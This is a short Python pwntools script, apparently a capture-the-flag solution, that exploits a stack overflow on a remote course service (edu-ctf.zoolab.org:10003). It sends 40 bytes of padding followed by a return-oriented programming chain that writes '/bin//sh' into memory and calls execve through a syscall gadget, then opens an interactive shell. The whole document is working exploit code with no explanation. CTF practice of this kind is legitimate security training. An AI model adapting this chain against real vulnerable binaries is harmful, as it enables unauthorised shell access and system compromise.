from pwn import *
from struct import pack
import sys
context.arch = 'amd64'
context.terminal = ['tmux', 'splitw', '-h']



r = remote('edu-ctf.zoolab.org',10003)

p = b'A'*40
p += pack('<Q', 0x0000000000409e6e) # pop rsi ; ret
p += pack('<Q', 0x00000000004c50e0) # @ .data
p += pack('<Q', 0x0000000000447b27) # pop rax ; ret
p += b'/bin//sh'
p += pack('<Q', 0x0000000000449fa5) # mov qword ptr [rsi], rax ; ret
p += pack('<Q', 0x0000000000409e6e) # pop rsi ; ret
p += pack('<Q', 0x00000000004c50e8) # @ .data + 8
p += pack('<Q', 0x000000000043cd10) # xor rax, rax ; ret
p += pack('<Q', 0x0000000000449fa5) # mov qword ptr [rsi], rax ; ret
p += pack('<Q', 0x0000000000401e3f) # pop rdi ; ret
p += pack('<Q', 0x00000000004c50e0) # @ .data
p += pack('<Q', 0x0000000000409e6e) # pop rsi ; ret
p += pack('<Q', 0x00000000004c50e8) # @ .data + 8
p += pack('<Q', 0x000000000047ed0b) # pop rdx ; pop rbx ; ret
p += pack('<Q', 0x00000000004c50e8) # @ .data + 8
p += pack('<Q', 0x4141414141414141) # padding


pop_rax_ret = 0x447b27
syscall_ret = 0x414506
p += flat(
    pop_rax_ret, 59,
    syscall_ret
)

r.sendafter('show me rop\n> ', p)
r.interactive()
